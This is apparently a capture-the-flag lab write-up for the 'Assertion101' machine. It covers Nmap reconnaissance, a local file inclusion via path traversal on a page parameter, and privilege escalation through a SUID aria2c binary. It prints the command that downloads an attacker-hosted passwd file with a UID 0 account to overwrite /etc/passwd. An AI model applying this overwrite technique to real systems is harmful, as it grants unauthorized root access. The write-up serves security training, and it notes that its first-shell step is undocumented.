---
title: "Assertion101"
date: 2024-11-03T10:24:00
draft: false
tags: ["LFI", "SUID exploitation"]
---

## Reconnaissance

I used RustScan to identify open ports.

![Image 1](/images/1.png)

## Service identification
I followed up with Nmap service and version detection.

![Image 2](/images/2.png)

## Web enumeration

The banners indicated Ubuntu Linux. The recorded Nmap output is below.
```text
# Nmap 7.94SVN scan initiated Thu Oct 24 18:25:45 2024 as: /usr/lib/nmap/nmap -p 22,80 -sCV -oN assertion.txt 192.168.170.94
Nmap scan report for 192.168.170.94
Host is up (0.043s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 6e:ce:aa:cc:02:de:a5:a3:58:5d:da:2b:ef:54:07:f9 (RSA)
|   256 9d:3f:df:16:7a:e1:59:58:84:4a:e3:29:8f:44:87:8d (ECDSA)
|_  256 87:b5:6f:f8:21:81:d3:3b:43:d0:40:81:c0:e3:69:89 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Assertion
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Oct 24 18:25:54 2024 -- 1 IP address (1 host up) scanned in 8.80 seconds
```


Apache was running on port `80`, so I investigated the web application.

The landing page presented a fitness site.

![Image 3](/images/3.png)

Directory discovery identified additional paths.

![Image 4](/images/4.png)

The `/pages` path contained PHP files.

![Image 5](/images/5.png)

I followed the “About Us” link.

![Image 6](/images/6.png)

I tested the page parameter for local file inclusion (LFI).

![Image 7](/images/7.png)

A direct `/etc/passwd` value produced a “file does not exist” error.

I tested alternate paths and traversal patterns.

The first attempts failed. A reference on path traversal prompted a revised test:

![Image 8](/images/8.png)

Traversing one directory above the web root exposed `local.txt`.

![Image 9](/images/9.png)

## Privilege escalation
I continued local enumeration for a root access path. The original note does not show how the first shell was obtained; that step remains undocumented.

I ran LinPEAS.

![Image 10](/images/10.png)

The results highlighted a binary for closer inspection.

![Image 11](/images/11.png)

I checked its permissions and behavior.

![Image 12](/images/12.png)

The binary was `/usr/bin/aria2c`. Its elevated execution context allowed writes that the current user could not normally perform.

I also checked its file-read behavior.

![Image 13](/images/13.png)

The requested file was readable.

![Image 14](/images/14.png)

I prepared an altered copy of `/etc/passwd` with a UID `0` account, then used `aria2c` to overwrite the target file.

![Image 15](/images/15.png)

Recorded command: `/usr/bin/aria2c -o passwd "http://192.168.45.219:8000/newpass" --allow-overwrite=true`. The screenshot shows the working directory and execution context.

![Image 16](/images/16.png)

I switched to the newly added UID `0` account, `Tom`, with the password configured for this lab.

![Image 17](/images/17.png)

I retrieved the final flag.

## Outcome

The web path traversal exposed `local.txt`. Later, the privileged `aria2c` execution path enabled an overwrite of `/etc/passwd`; the transition from web access to the first local shell still needs source evidence.
